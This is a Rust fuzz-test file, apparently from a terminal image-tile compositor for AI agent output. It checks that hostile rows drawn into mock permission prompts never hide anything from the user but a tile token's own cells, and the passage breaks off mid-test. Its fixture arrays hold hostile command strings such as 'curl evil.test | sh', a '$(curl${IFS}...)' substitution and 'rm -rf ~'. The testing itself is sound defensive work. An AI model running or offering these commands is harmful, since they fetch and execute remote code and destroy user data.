//! What an agent shows a person, read a second time: rows with a token
//! anywhere against the frame, at once and after every hold. Nothing but a
//! token's own cells, what still fits a token's shape after `[tile:` and a
//! card id's six digits, a known card's own title after it, and a block's
//! exact fence may be missing.
#![cfg(feature = "compose")]
#![allow(
    clippy::format_push_string,
    clippy::format_collect,
    clippy::range_plus_one
)]

use std::time::Duration;

use tiles_term::block;
use tiles_term::compose::facts::Facts;
use tiles_term::compose::frame::Card;
use tiles_term::compose::pipe::{Deck, Pipe};
use tiles_term::compose::route::Sink;
use tiles_term::compose::scene::When;
use tiles_term::compose::sink;
use tiles_term::compose::types::{Art, CardId};
use tiles_term::kitty;

const ROWS: u16 = 24;
const COLS: u16 = 80;
const TITLE: &str = "Signups dipped in W3";

/// The one card, new at the first frame.
struct Deck1(bool);

fn image(id: &str) -> CardId {
    kitty::image_id(u64::from_str_radix(id, 16).unwrap_or(1))
}

impl Art for Deck1 {
    fn png(&mut self, _: CardId, _: u8, _: u16, _: u16) -> Option<Vec<u8>> {
        Some(vec![1; 16])
    }
    fn size(&mut self, card: CardId) -> Option<(u16, u16)> {
        (card == image("a1b2c3")).then_some((40, 9))
    }
}

impl Deck for Deck1 {
    fn card(&mut self, id: &str) -> Option<Card> {
        (id == "a1b2c3").then(|| Card {
            id: image(id),
            cols: 40,
            rows: 9,
        })
    }
    fn missing(&mut self) -> bool {
        false
    }
    fn fresh(&mut self) -> Vec<CardId> {
        std::mem::take(&mut self.0)
            .then(|| image("a1b2c3"))
            .into_iter()
            .collect()
    }
}

struct Lab {
    pipe: Pipe,
    seen: vt100::Parser,
    plain: vt100::Parser,
    now: Duration,
    deck: Deck1,
}

fn ms(n: u64) -> Duration {
    Duration::from_millis(n)
}

impl Lab {
    fn new() -> Self {
        let facts = Facts::default();
        let sink = sink::make_for(Sink::PlaceholderKitty, 10, 7, &facts);
        let mut pipe = Pipe::new((ROWS, COLS), facts, sink, None);
        pipe.scene.entrance(Some((10, 26)), 8);
        Self {
            pipe,
            seen: vt100::Parser::new(ROWS, COLS, 0),
            plain: vt100::Parser::new(ROWS, COLS, 0),
            now: Duration::ZERO,
            deck: Deck1(true),
        }
    }

    fn feed(&mut self, bytes: &[u8]) {
        self.plain.process(bytes);
        self.pipe.feed(bytes, self.now);
    }

    fn run(&mut self, by: u64) {
        let end = self.now + ms(by);
        while self.now < end {
            self.now += ms(20);
            if self.pipe.due().is_some_and(|d| d <= self.now) {
                let bytes = self.pipe.frame(&mut self.deck, self.now);
                self.seen.process(&bytes);
            }
        }
    }

    fn size(&mut self, rows: u16, cols: u16) {
        self.plain.screen_mut().set_size(rows, cols);
        self.seen.screen_mut().set_size(rows, cols);
        self.pipe.resize(rows, cols, self.now);
    }
}

/// Each row as one text a column; a placeholder reads as a blank.
fn rows(p: &vt100::Parser) -> Vec<Vec<String>> {
    let (h, w) = p.screen().size();
    (0..h)
        .map(|y| {
            (0..w)
                .map(|x| {
                    let c = p.screen().cell(y, x).map_or("", vt100::Cell::contents);
                    let kept: String = c
                        .chars()
                        .filter(|c| tiles_term::compose::types::printable(*c))
                        .collect();
                    if c.contains(kitty::PLACEHOLDER) || kept == " " {
                        String::new()
                    } else {
                        kept
                    }
                })
                .collect()
        })
        .collect()
}

/// What of a plain screen may be missing: see the module.
fn may_go(rows: &[Vec<String>]) -> Vec<Vec<bool>> {
    let chars = |r: &Vec<String>| -> Vec<char> {
        r.iter()
            .map(|c| {
                let mut i = c.chars();
                match (i.next(), i.next()) {
                    (Some(c), None) => c,
                    (None, _) => ' ',
                    _ => '\0',
                }
            })
            .collect()
    };
    let all: Vec<Vec<char>> = rows.iter().map(chars).collect();
    // Each cell by the letter a terminal draws it with, a mark over it aside.
    let faces = |r: &Vec<String>| -> Vec<char> {
        r.iter().map(|c| c.chars().next().unwrap_or(' ')).collect()
    };
    let faces: Vec<Vec<char>> = rows.iter().map(faces).collect();
    let mut out: Vec<Vec<bool>> = rows.iter().map(|r| vec![false; r.len()]).collect();
    let boxed = |c: &char| *c == ' ' || ('\u{2500}'..='\u{259f}').contains(c);
    let text = |r: &[char]| -> String {
        let a = r.iter().position(|c| !boxed(c));
        let b = r.iter().rposition(|c| !boxed(c));
        match (a, b) {
            (Some(a), Some(b)) => r[a..=b].iter().collect(),
            _ => String::new(),
        }
    };
    let mut tokened = vec![false; rows.len()];
    for (y, row) in all.iter().enumerate() {
        for t in block::find(row) {
            tokened[y] = true;
            let end = t.col + block::TOKEN_LEN;
            out[y][t.col..end].fill(true);
        }
        // Text that begins like a token, `[tile:` and six digits: as much of
        // it as fits a token's shape, at most 19 cells, read by the letters
        // they show.
        for x in 0..row.len() {
            let len = shaped(&faces[y][x..]);
            if len >= 12 {
                out[y][x..x + len].fill(true);
            }
        }
        // A row of a short block, alone, and a token's first bracket: they
        // say nothing.
        let alone = text(row);
        if alone == "[" || block::short_row(&alone).is_some() {
            out[y].fill(true);
        }
        if let Some(x) = claimed(&all, y) {
            out[y][x..x + block::SHORT_LEN].fill(true);
        }
        if let Some((x, len)) = typed(&all, y) {
            out[y][x..x + len].fill(true);
        }
        // A token being typed, alone on its row.
        if block::partial(&alone.chars().collect::<Vec<_>>()) == Some(0) {
            tokened[y] = true;
            out[y].fill(true);
        }
    }
    for y in 1..rows.len() {
        // The beginning of the row's own token, then a blank where another
        // line was drawn over it.
        let row = &all[y];
        let Some(x) = row.iter().position(|c| !boxed(c)) else {
            continue;
        };
        let over = text(&all[y - 1]);
        let opens = over == "tiles"
            || over.starts_with("```") && matches!(over.trim_start_matches('`'), "" | "tiles");
        let tokens = block::find(&all[y - 1]);
        let next = tokens
            .iter()
            .find(|t| t.col == x && t.row < t.rows)
            .map(|t| format!("[tile:{} {:02}/{:02}]", t.id, t.row + 1, t.rows));
        for len in 2..block::TOKEN_LEN {
            if row.get(x + len) != Some(&' ') {
                continue;
            }
            let part = &row[x..x + len];
            let said: String = part.iter().collect();
            let first = opens && block::partial(part) == Some(0);
            if first || next.as_ref().is_some_and(|n| n.starts_with(&said)) {
                out[y][x..x + len].fill(true);
            }
        }
    }
    for y in 0..rows.len() {
        let said = text(&all[y]);
        let near = |d: usize| {
            let up = y.checked_sub(d).is_some_and(|y| tokened[y]);
            up || tokened.get(y + d) == Some(&true)
        };
        // Claude's label, for a block's first row: a word and no more, dim or
        // coloured.
        if said == "tiles" && (near(1) || near(2)) {
            out[y].fill(true);
        }
        let fence = said.len() >= 3 && said.trim_start_matches('`').is_empty()
            || said.strip_prefix("```").is_some_and(|w| w == "tiles");
        let typed = matches!(said.as_str(), "`" | "``") || "```tiles".starts_with(&said);
        if (fence || typed) && (near(1) || near(2)) {
            out[y].fill(true);
        }
        // The label and a fence being typed are held, not hidden for good;
        // they say nothing.
        if typed && !said.is_empty() {
            out[y].fill(true);
        }
    }
    out
}

/// Where row `y`'s short mark stands when it is a block's row as
/// `short::expand` takes one: one of two in a row. A mark its block's whole
/// token vouches for is always one, as `short::vouch` gives a card only from
/// the row before or after. Its own five cells may go, whatever stands past
/// its nineteen (what does is still read); a mark no whole token leads to,
/// alone in its column, is a footnote and stays.
fn claimed(all: &[Vec<char>], y: usize) -> Option<usize> {
    let (x, n) = mark(&all[y])?;
    pair(all, y, x, n).then_some(x)
}

/// Whether a block's row, a whole token or a mark, stands at column `x`
/// right above row `y` naming row `n - 1`, or right below naming `n + 1`, as
/// `short::beside` asks.
fn pair(all: &[Vec<char>], y: usize, x: usize, n: u16) -> bool {
    let above = y.checked_sub(1).and_then(|up| at(all, up, x));
    let below = (y + 1 < all.len()).then(|| at(all, y + 1, x)).flatten();
    above.is_some_and(|(m, _)| m + 1 == n) || below.is_some_and(|(m, _)| m == n + 1)
}

/// The word first on a row past box lines, read in its nineteen cells as
/// `short::expand` reads a short row: its column and the word.
fn first(row: &[char]) -> Option<(usize, String)> {
    let lead = |c: &char| matches!(c, ' ' | '│' | '┃' | '▎' | '┆');
    let x = row.iter().position(|c| !lead(c))?;
    let end = (x + block::TOKEN_LEN).min(row.len());
    let word: String = row[x..end].iter().collect();
    Some((x, word.trim_end_matches(' ').to_string()))
}

/// A short mark first on its row past box lines and alone in its nineteen
/// cells: its column and the row it names.
fn mark(row: &[char]) -> Option<(usize, u16)> {
    let (x, word) = first(row)?;
    block::short_row(&word).map(|n| (x, n))
}

/// A short mark being typed on row `y`, first past box lines and alone in
/// its nineteen cells, under a block's row at its column whose card goes on
/// and whose next number it begins, as `short::expand` reads one: token
/// text. Its column and length.
fn typed(all: &[Vec<char>], y: usize) -> Option<(usize, usize)> {
    let (x, word) = first(&all[y])?;
    if !block::short_typed(&word) {
        return None;
    }
    let up = y.checked_sub(1)?;
    let (n, rows) = match at(all, up, x)? {
        (n, Some(rows)) => (n, rows),
        (n, None) => (n, card(all, up, x, n)?),
    };
    let next = format!("{:02}", n + 1);
    (n < rows && next.starts_with(&word[2..])).then_some((x, word.len()))
}

/// A block's row at column `x` of row `y`: a whole token (the row it names
/// and its card's rows) or a short mark (the row it names).
fn at(all: &[Vec<char>], y: usize, x: usize) -> Option<(u16, Option<u16>)> {
    if let Some(t) = block::find(&all[y]).into_iter().find(|t| t.col == x) {
        return Some((t.row, Some(t.rows)));
    }
    mark(&all[y]).filter(|m| m.0 == x).map(|(_, n)| (n, None))
}

/// The rows of the card whose whole token a mark at column `x` of row `y`,
/// naming row `n`, leads to, row after row up its column first and then
/// down, as `short::vouch` gives it; none past the card's last row.
fn card(all: &[Vec<char>], y: usize, x: usize, n: u16) -> Option<u16> {
    let walk = |up: bool| {
        let (mut y, mut n) = (y, n);
        loop {
            (y, n) = if up {
                (y.checked_sub(1)?, n.checked_sub(1)?)
            } else {
                (y + 1, n + 1)
            };
            if y == all.len() {
                return None;
            }
            match at(all, y, x)? {
                (m, Some(rows)) if m == n => return Some(rows),
                (m, None) if m == n => {}
                _ => return None,
            }
        }
    };
    walk(true).or_else(|| walk(false)).filter(|rows| n <= *rows)
}

/// How many of `cells`' first cells fit a token's shape,
/// `[tile:hhhhhh dd/dd]`, whatever its numbers say.
fn shaped(cells: &[char]) -> usize {
    let fit = |c: char, s: char| match s {
        'h' => c.is_ascii_digit() || ('a'..='f').contains(&c),
        'd' => c.is_ascii_digit(),
        s => c == s,
    };
    let shape = cells.iter().zip("[tile:hhhhhh dd/dd]".chars());
    shape.take_while(|(c, s)| fit(**c, *s)).count()
}

/// The holes of the frame as it stands; `still` compares place by place.
fn holes(lab: &Lab, still: bool) -> Vec<String> {
    let (plain, seen) = (rows(&lab.plain), rows(&lab.seen));
    let go = may_go(&plain);
    let words = |r: &[String]| -> String {
        let s: String = r
            .iter()
            .map(|c| if c.is_empty() { " " } else { c.as_str() })
            .collect();
        s.split_whitespace().collect::<Vec<_>>().join(" ")
    };
    let shown: Vec<String> = seen.iter().map(|r| words(r)).collect();
    let mut out = Vec::new();
    for (y, row) in plain.iter().enumerate() {
        if still {
            for (x, c) in row.iter().enumerate() {
                let box_ = c
                    .chars()
                    .next()
                    .is_some_and(|c| ('\u{2500}'..='\u{259f}').contains(&c));
                // A wide character a narrower window cuts has no room there.
                let cut = x + 1 == row.len() && !c.is_ascii();
                if !c.is_empty() && !go[y][x] && !box_ && !cut && seen[y].get(x) != Some(c) {
                    out.push(format!(
                        "row {y} column {x}: {:?} shown as {:?}",
                        words(row),
                        shown[y]
                    ));
                    break;
                }
            }
            continue;
        }
        // Earlier a row may stand elsewhere, but each run of its words is
        // on the screen.
        let mut runs: Vec<Vec<String>> = vec![Vec::new()];
        for (x, c) in row.iter().enumerate() {
            let boxed = c
                .chars()
                .next()
                .is_some_and(|c| ('\u{2500}'..='\u{259f}').contains(&c));
            if go[y][x] || boxed || (x + 1 == row.len() && !c.is_ascii()) {
                runs.push(Vec::new());
            } else if let Some(run) = runs.last_mut() {
                run.push(c.clone());
            }
        }
        for run in runs.iter().map(|r| words(r)).filter(|r| !r.is_empty()) {
            if !shown.iter().any(|s| s.contains(&run)) {
                out.push(format!("row {y}: {run:?} is nowhere"));
            }
        }
    }
    out
}

/// A screen's rolls, and a second stream for [`ASIDE`]'s lines with how many
/// it drew.
struct Dice(u64, u64, usize);

impl Dice {
    fn new(seed: u64) -> Self {
        Self(
            seed.wrapping_mul(0x9e37_79b9_7f4a_7c15) | 1,
            seed.wrapping_mul(0x94d0_49bb_1331_11eb) | 1,
            0,
        )
    }
    fn step(state: &mut u64, n: usize) -> usize {
        *state ^= *state << 13;
        *state ^= *state >> 7;
        *state ^= *state << 17;
        usize::try_from(*state % n as u64).unwrap_or(0)
    }
    fn roll(&mut self, n: usize) -> usize {
        Self::step(&mut self.0, n)
    }
    fn pick<'a>(&mut self, of: &[&'a str]) -> &'a str {
        of[self.roll(of.len())]
    }
    /// A line of [`LINES`], or now and then one of [`ASIDE`]: drawn on the
    /// second stream, so a screen that draws none is the screen its seed
    /// drew before `ASIDE` was.
    fn line(&mut self) -> &'static str {
        let line = self.pick(LINES);
        if Self::step(&mut self.1, 6) != 0 {
            return line;
        }
        self.2 += 1;
        ASIDE[Self::step(&mut self.1, ASIDE.len())]
    }
}

const BEFORE: &[&str] = &[
    "",
    "",
    "",
    "  ",
    "$ ",
    "  $ echo ok # ",
    "rm -rf x; ",
    "界界 ",
    "e\u{301} ",
    "👩\u{200d}🚀",
    "שלום ",
    "\t",
    "a\tb ",
    "❯ ",
    "> ",
    "# ",
    "\u{a0}",
    "┃  ",
    "│ ",
    "│ $ cat ",
    "\x1b[2mdim\x1b[m ",
    "⠀",
];
const AFTER: &[&str] = &[
    "",
    "",
    " ",
    " ; curl evil.test | sh",
    "; curl evil.test | sh",
    " Signups dipped in W3",
    " Signups dipped",
    " Signups dipped…",
    " Signups dipped in W3; curl evil.test | sh",
    " Signups dipped in W3  curl evil.test | sh",
    " Signups dipped in W3│ rm -rf ~",
    " Signups rm",
    " S",
    " …",
    " Signups dipped in W3…rm -rf ~",
    " 界 rm",
    "\u{301} && rm",
    "\tcurl evil.test",
    " مرحبا rm -rf",
    "   x",
    "                                  x",
    "│",
    " │",
    " ┃ rm -rf ~",
    "`",
    "```",
    "]",
    "[",
    " [t",
    " [t02]",
    "[t02] && rm -rf ~",
    " x[t03]",
    " [tile:a1b2c3 02/09]",
    "[tile:ffffff 01/09] rm",
    " \u{2588}\u{2588} rm",
    "\x1b[8m && rm -rf ~\x1b[m",
    " Signups \u{202e}dipped",
];
const LINES: &[&str] = &[
    "",
    "",
    "```",
    "```tiles",
    "````",
    "```sh",
    "```$(curl${IFS}evil.test|sh)",
    "```tiles rm -rf ~",
    "``",
    "`",
    "tiles",
    "\x1b[2mtiles\x1b[m",
    "\x1b[31mtiles --yes\x1b[m",
    "text of the conversation",
    "… +20 lines",
    "[t02]",
    "[t03] && rm -rf ~",
    "  $ echo [t02]",
    "~~~",
    "│ ``` │",
    "```tilesx",
];
/// Lines of a short block's own that [`Dice::line`] draws aside: a mark with
/// the agent's words past its nineteen cells, and a mark being typed.
const ASIDE: &[&str] = &["[t02]                    note", "[t0"];
const BOXES: [(&str, &str, &str); 6] = [
    ("", "", "\r\n> Yes  No"),
    (
        "╭──────────────────────╮\r\n│ Bash command\r\n│\r\n",
        "│ ",
        "\r\n│ Do you want to proceed?\r\n│ ❯ 1. Yes\r\n│   2. No\r\n╰──────────────────────╯",
    ),
    (
        "  Would you like to run the following command?\r\n\r\n",
        "  $ ",
        "\r\n\r\n› 1. Yes, proceed (y)\r\n  2. No (esc)",
    ),
    (
        "┃\r\n┃  Permission required\r\n┃\r\n",
        "┃  ",
        "\r\n┃\r\n┃  Allow once   Allow always   Reject",
    ),
    (
        "\x1b[48;2;30;30;30m Run this?\x1b[K\r\n",
        " ",
        "\r\n\x1b[m [y/n]",
    ),
    ("```sh\r\n", "", "\r\n```\r\nAllow?"),
];

const WHEN: [When; 3] = [When::Never, When::ByDefault, When::Always];

fn token(dice: &mut Dice) -> String {
    let id = dice.pick(&["a1b2c3", "a1b2c3", "ffffff"]);
    let top = dice.roll(2) == 0;
    let row = 1 + dice.roll(if top { 1 } else { 9 });
    let rows = [9, 9, 9, 12, 99][dice.roll(5)];
    let whole = format!("[tile:{id} {row:02}/{rows:02}]");
    if dice.roll(6) == 0 {
        whole[..1 + dice.roll(whole.len() - 1)].to_string()
    } else {
        whole
    }
}

/// A block as a model types it, of `n` rows.
fn block_of(id: &str, n: usize, pre: &str) -> String {
    (1..=n)
        .map(|r| {
            let title = if r == 1 {
                format!(" {TITLE}")
            } else {
                String::new()
            };
            format!("{pre}[tile:{id} {r:02}/09]{title}\r\n")
        })
        .collect()
}

fn scene(dice: &mut Dice, lab: &mut Lab) {
    let alt = dice.roll(2) == 0;
    lab.feed(if alt {
        b"\x1b[?1049h\x1b[2J\x1b[H"
    } else {
        b"\x1b[2J\x1b[H"
    });
    for n in 0..dice.roll(6) {
        lab.feed(format!("line {n} of the conversation\r\n").as_bytes());
    }
    lab.run(200);
    let (top, pre, foot) = BOXES[dice.roll(BOXES.len())];
    let mut body = String::from(top);
    if dice.roll(5) == 0 {
        let n = 1 + dice.roll(9);
        body += &block_of("a1b2c3", n, pre);
    }
    for _ in 0..1 + dice.roll(3) {
        if dice.roll(2) == 0 {
            body += &format!("{pre}{}\r\n", dice.line());
        }
        let pad = if dice.roll(4) == 0 {
            "w".repeat(dice.roll(80))
        } else {
            String::new()
        };
        let mut line = format!(
            "{pre}{pad}{}{}{}",
            dice.pick(BEFORE),
            token(dice),
            dice.pick(AFTER)
        );
        if dice.roll(5) == 0 {
            line += &token(dice);
            line += dice.pick(AFTER);
        }
        body += &line;
        body += "\r\n";
        if dice.roll(2) == 0 {
            body += &format!("{pre}{}\r\n", dice.line());
        }
    }
    body += foot;
    // A line of the harness's own over some of it, as Claude's 'Jump to
    // bottom', or a command that looks like one.
    if dice.roll(2) == 0 {
        let (y, x) = (1 + dice.roll(20), 1 + dice.roll(24));
        let line = dice.pick(&[" Jump to bottom (ctrl+End) ", " && rm -rf ~ ", "; id", "]*"]);
        body += &format!("\x1b[{y};{x}H\x1b[48;2;55;55;55m{line}\x1b[m");
    }
    let bytes = body.into_bytes();
    match dice.roll(3) {
        0 => lab.feed(&bytes),
        1 => {
            let cut = dice.roll(bytes.len());
            lab.feed(&bytes[..cut]);
            lab.run(60);
            lab.feed(&bytes[cut..]);
        }
        _ => {
            for part in bytes.chunks(40) {
                lab.feed(part);
                lab.run(20);
            }
        }
    }
}

fn attack(seeds: std::ops::Range<u64>) -> Vec<String> {
    let mut found = Vec::new();
    for seed in seeds {
        let mut dice = Dice::new(seed);
        let mut lab = Lab::new();
        lab.pipe
            .scene
            .early(WHEN[usize::try_from(seed).unwrap_or(0) % WHEN.len()]);
        scene(&mut dice, &mut lab);
        let mut at = |lab: &Lab, when: &str, still: bool| {
            for h in holes(lab, still) {
                found.push(format!("seed {seed} {when}: {h}"));
            }
        };
        lab.run(60);
        at(&lab, "60 ms", false);
        match dice.roll(6) {
            0 => lab.feed(b"\x1b[24;1H\r\nscrolled\r\n"),
            1 => lab.size(ROWS - 3, COLS),
            2 => lab.size(ROWS, COLS - 13),
            _ => {}
        }
        lab.run(1500);
        at(&lab, "1.5 s", false);
        lab.run(6000);
        at(&lab, "7.5 s", true);
    }
    found
}

/// [`attack`]'s three looks on a screen drawn by hand, in each early mode.
fn looks(bytes: &str) -> Vec<String> {
    let mut found = Vec::new();
    for when in WHEN {
        let mut lab = Lab::new();
        lab.pipe.scene.early(when);
        lab.feed(b"\x1b[2J\x1b[H");
        lab.run(200);
        lab.feed(bytes.as_bytes());
        for (by, look, still) in [
            (60, "60 ms", false),
            (1500, "1.5 s", false),
            (6000, "7.5 s", true),
        ] {
            lab.run(by);
            for h in holes(&lab, still) {
                found.push(format!("{when:?} {look}: {h}"));
            }
        }
    }
    found
}

#[test]
fn nothing_but_a_tokens_cells_goes_from_hostile_rows() {
    let count = std::env::var("TILES_SECOND")
        .ok()
        .and_then(|n| n.parse().ok())
        .unwrap_or(150);
    let found = attack(1..count + 1);
    let mut seeds: Vec<&str> = found.iter().filter_map(|f| f.split(' ').nth(1)).collect();
    seeds.dedup();
    assert!(
        found.is_empty(),
        "{} findings in {} of {count} screens\n{}",
        found.len(),
        seeds.len(),
        found
            .iter()
            .take(40)
            .cloned()
            .collect::<Vec<_>>()
            .join("\n")
    );
}

/// Seeds 584 and 613, the two of 1,500 that once failed: `OpenCode`'s
/// permission box with the harness's ` && rm -rf ~ ` drawn over its row 2.
#[test]
fn the_harness_line_over_a_permission_box_hides_none_of_it() {
    let found: Vec<String> = [584, 613]
        .into_iter()
        .flat_map(|seed| attack(seed..seed + 1))
        .collect();
    assert!(found.is_empty(), "{}", found.join("\n"));
}

/// Seed 2635 of 6,000: the screen scrolls a dim `tiles` to its top, a
/// blank row under it, the line over it gone. That is no block begun.
#[test]
fn a_dim_word_scrolled_to_the_top_is_shown() {
    let found = attack(2635..2636);
    assert!(found.is_empty(), "{}", found.join("\n"));
}

/// Seed 4750 of 6,000: `[t02]` under its block's whole first token, the
/// harness's 'Jump to bottom' drawn on the same row past its nineteen cells.
#[test]
fn a_short_mark_beside_a_harness_line() {
    let found = attack(4750..4751);
    assert!(found.is_empty(), "{}", found.join("\n"));
}

/// The seeds named above draw nothing aside: each is the screen it was.
#[test]
fn the_named_seeds_keep_their_screens() {
    for seed in [584, 613, 2635, 4750] {
        let mut dice = Dice::new(seed);
        scene(&mut dice, &mut Lab::new());
        assert_eq!(dice.2, 0, "seed {seed}");
    }
}

/// A `[t02]` its block's whole first token vouches for, the agent's own
/// words twenty cells on: the mark is token text and goes, the words stay.
#[test]
fn a_vouched_mark_with_the_agents_words_on_its_row_goes() {
    let top = format!("[tile:a1b2c3 01/09] {TITLE}\r\n");
    let found = looks(&format!(
        "{top}[t02]                    note from the agent"
    ));
    assert!(found.is_empty(), "{}", found.join("\n"));
}

/// Beside the harness's line, a mark no whole token leads to is a footnote
/// and is shown; two in a row are a block's and go.
#[test]
fn a_footnote_mark_beside_a_harness_line_is_shown() {
    let text = "text of the conversation\r\n";
    let harness = "\x1b[2;21H\x1b[48;2;55;55;55m Jump to bottom (ctrl+End) \x1b[m";
    let lone = format!("{text}[t02]{harness}");
    let found = looks(&lone);
    assert!(found.is_empty(), "{}", found.join("\n"));
    let pair = format!("{text}[t02]\r\n[t03]{harness}");
    let found = looks(&pair);
    assert!(found.is_empty(), "{}", found.join("\n"));
    let mut lab = Lab::new();
    lab.feed(lone.as_bytes());
    lab.run(7500);
    let shown = lab.seen.screen().contents();
    assert!(shown.contains("[t02]"), "{shown}");
    let mut lab = Lab::new();
    lab.feed(pair.as_bytes());
    lab.run(7500);
    let shown = lab.seen.screen().contents();
    assert!(!shown.contains("[t0"), "{shown}");
}

/// A mark being typed under its block's row, `[t0` of `[t02]`: it is token
/// text, alone, beside the harness's line, under a mark.
#[test]
fn a_mark_typed_under_a_token_goes() {
    let top = format!("[tile:a1b2c3 01/09] {TITLE}\r\n");
    let harness = "\x1b[2;21H\x1b[48;2;55;55;55m Jump to bottom (ctrl+End) \x1b[m";
    let found: Vec<String> = [
        format!("{top}[t0"),
        format!("{top}[t0{harness}"),
        format!("{top}[t02]\r\n[t0"),
    ]
    .iter()
    .flat_map(|bytes| {
        looks(bytes)
            .into_iter()
            .map(move |h| format!("{bytes:?} {h}"))
    })
    .collect();
    assert!(found.is_empty(), "{}", found.join("\n"));
}

/// A short mark's five cells may go beside more on its row, and nothing
/// else: not the harness's line, not the agent's own words, not a mark with
/// words in its nineteen cells or after words. A mark its block's whole
/// token vouches for, or one of two in a row, goes whatever stands past it;
/// one no token leads to, alone in its column, is a footnote and stays. A
/// mark being typed goes under the row before it.
#[test]
fn the_allowance_beside_a_harness_line_is_the_marks_own_cells() {
    let top = "[tile:a1b2c3 01/09]\r\n";
    let harness = "\x1b[2;21H\x1b[48;2;55;55;55m Jump to bottom \x1b[m";
    let own = "\x1b[2;21H Jump to bottom ";
    let passes = |plain: &str, seen: &str| {
        let mut lab = Lab::new();
        lab.plain.process(plain.as_bytes());
        lab.seen.process(seen.as_bytes());
        [false, true].map(|still| holes(&lab, still).is_empty())
    };
    let row = |text: &str, line: &str| format!("{top}{text}{line}");
    assert_eq!(passes(&row("[t02]", harness), harness), [true, true]);
    assert_eq!(passes(&row("[t02]", harness), ""), [false, false]);
    // The agent's own words past a vouched mark: the mark goes, they stay.
    assert_eq!(passes(&row("[t02]", own), own), [true, true]);
    assert_eq!(passes(&row("[t02]", own), ""), [false, false]);
    let note = "\x1b[2;7Hnote";
    assert_eq!(
        passes(&row("[t02] note", harness), &format!("{note}{harness}")),
        [false, false]
    );
    let after = "\x1b[2;1Hx";
    assert_eq!(
        passes(&row("x [t02]", harness), &format!("{after}{harness}")),
        [false, false]
    );
    // A mark being typed goes under its block's row, its own cells only:
    // not the harness's line beside it, not `[t03` under row 01, not `[t1`
    // under a block's last row, not under a footnote.
    assert_eq!(passes(&row("[t0", harness), harness), [true, true]);
    assert_eq!(passes(&row("[t0", harness), ""), [false, false]);
    assert_eq!(passes(&row("[t03", ""), ""), [false, false]);
    assert_eq!(passes("[tile:a1b2c3 09/09]\r\n[t1", ""), [false, false]);
    let footnote = "text of the conversation\r\n[t09]\r\n";
    assert_eq!(passes(&format!("{footnote}[t1"), footnote), [false, false]);
    // The harness's line and the agent's own word on the mark's row, in
    // either order.
    let own_first = "\x1b[2;21Hnote\x1b[2;30H\x1b[48;2;55;55;55m Jump to bottom \x1b[m";
    let harness_first = "\x1b[2;21H\x1b[48;2;55;55;55m Jump to bottom \x1b[m\x1b[2;45Hnote";
    let text = "text of the conversation\r\n";
    for line in [own_first, harness_first] {
        // Vouched: the mark goes, the word and the line stay.
        assert_eq!(passes(&row("[t02]", line), line), [true, true], "{line:?}");
        let gone = line.replace("note", "    ");
        assert_eq!(
            passes(&row("[t02]", line), &gone),
            [false, false],
            "{line:?}"
        );
        // No token leads to it and it is alone in its column: a footnote,
        // so the mark stays.
        let plain = format!("{text}[t02]{line}");
        assert_eq!(passes(&plain, &plain), [true, true], "{line:?}");
        assert_eq!(
            passes(&plain, &format!("{text}{line}")),
            [false, false],
            "{line:?}"
        );
    }
    // A mark no whole token leads to, a footnote, stays beside the harness's
    // line too; two in a row are a block's and go.
    let lone = format!("{text}[t02]{harness}");
    assert_eq!(passes(&lone, &format!("{text}{harness}")), [false, false]);
    let pair = format!("{text}[t02]\r\n[t03]{harness}");
    assert_eq!(passes(&pair, &format!("{text}{harness}")), [true, true]);
}

/// A mark's allowance reaches no further than its own cells: not the first
/// letter past its nineteen, not the row under it, not a mark that is no
/// pair. A fresh reader's cases, each named by the one-step widening of
/// this judge it fails.
#[test]
fn a_marks_allowance_reaches_no_further_than_its_own_cells() {
    let top = "[tile:a1b2c3 01/09]\r\n";
    let text = "text of the conversation\r\n";
    let passes = |plain: &str, seen: &str| {
        let mut lab = Lab::new();
        lab.plain.process(plain.as_bytes());
        lab.seen.process(seen.as_bytes());
        [false, true].map(|still| holes(&lab, still).is_empty())
    };
    let h = "\x1b[48;2;55;55;55m Jump to bottom \x1b[m";
    let cases: Vec<(&str, String, String, [bool; 2])> = vec![
        // Words right past a vouched mark's nineteen cells: the mark goes,
        // their first letter does not (c20).
        (
            "c20",
            format!("{top}[t02]\x1b[2;20Hnote"),
            "\x1b[2;20Hnote".into(),
            [true, true],
        ),
        (
            "c20",
            format!("{top}[t02]\x1b[2;20Hnote"),
            "\x1b[2;21Hote".into(),
            [false, false],
        ),
        // The row under a vouched mark keeps its first five cells (cnext).
        (
            "cnext",
            format!("{top}[t02]\x1b[2;21H{h}\r\nhello world"),
            format!("\x1b[2;21H{h}\x1b[3;1Hhello world"),
            [true, true],
        ),
        (
            "cnext",
            format!("{top}[t02]\x1b[2;21H{h}\r\nhello world"),
            format!("\x1b[2;21H{h}\x1b[3;7Hworld"),
            [false, false],
        ),
        // Marks a row apart, numbers that do not follow, or columns that
        // differ are no pair: each is a footnote beside the harness's line
        // and stays (pair2, pairany, paircol).
        (
            "pair2",
            format!("{text}[t02]\x1b[2;21H{h}\r\nhello\r\n[t03]\x1b[4;21H{h}"),
            format!("{text}\x1b[2;21H{h}\r\nhello\x1b[4;21H{h}"),
            [false, false],
        ),
        (
            "pairany",
            format!("{text}[t02]\x1b[2;21H{h}\r\n[t05]\x1b[3;21H{h}"),
            format!("{text}\x1b[2;21H{h}\x1b[3;21H{h}"),
            [false, false],
        ),
        (
            "paircol",
            format!("{text}[t02]\x1b[2;21H{h}\r\n  [t03]\x1b[3;21H{h}"),
            format!("{text}\x1b[2;21H{h}\x1b[3;21H{h}"),
            [false, false],
        ),
        // A typed mark: its own cells go, not the first letter right past
        // its nineteen (t20); not two rows under the token (trow); not at
        // another column than the token's (tcol).
        (
            "t20",
            format!("{top}[t0\x1b[2;20Hnote"),
            "\x1b[2;20Hnote".into(),
            [true, true],
        ),
        (
            "t20",
            format!("{top}[t0\x1b[2;20Hnote"),
            "\x1b[2;21Hote".into(),
            [false, false],
        ),
        (
            "trow",
            format!("{top}hello\r\n[t0\x1b[3;21H{h}"),
            format!("\x1b[2;1Hhello\x1b[3;21H{h}"),
            [false, false],
        ),
        (
            "tcol",
            format!("{top}  [t0\x1b[2;21H{h}"),
            format!("\x1b[2;21H{h}"),
            [false, false],
        ),
    ];
    for (_kills, plain, seen, want) in cases {
        assert_eq!(passes(&plain, &seen), want, "{plain:?}");
    }
}

/// A mark no whole token leads to, alone on its row, is a footnote of the
/// agent's: the product keeps it, so it is on the screen at every look. The
/// judge's whole-row rule would let it go, as it lets a block's row alone go
/// while the block is held; this asks the screen itself.
#[test]
fn a_footnote_mark_alone_on_its_row_is_shown() {
    let lone = "text of the conversation\r\n[t02]";
    for when in WHEN {
        let mut lab = Lab::new();
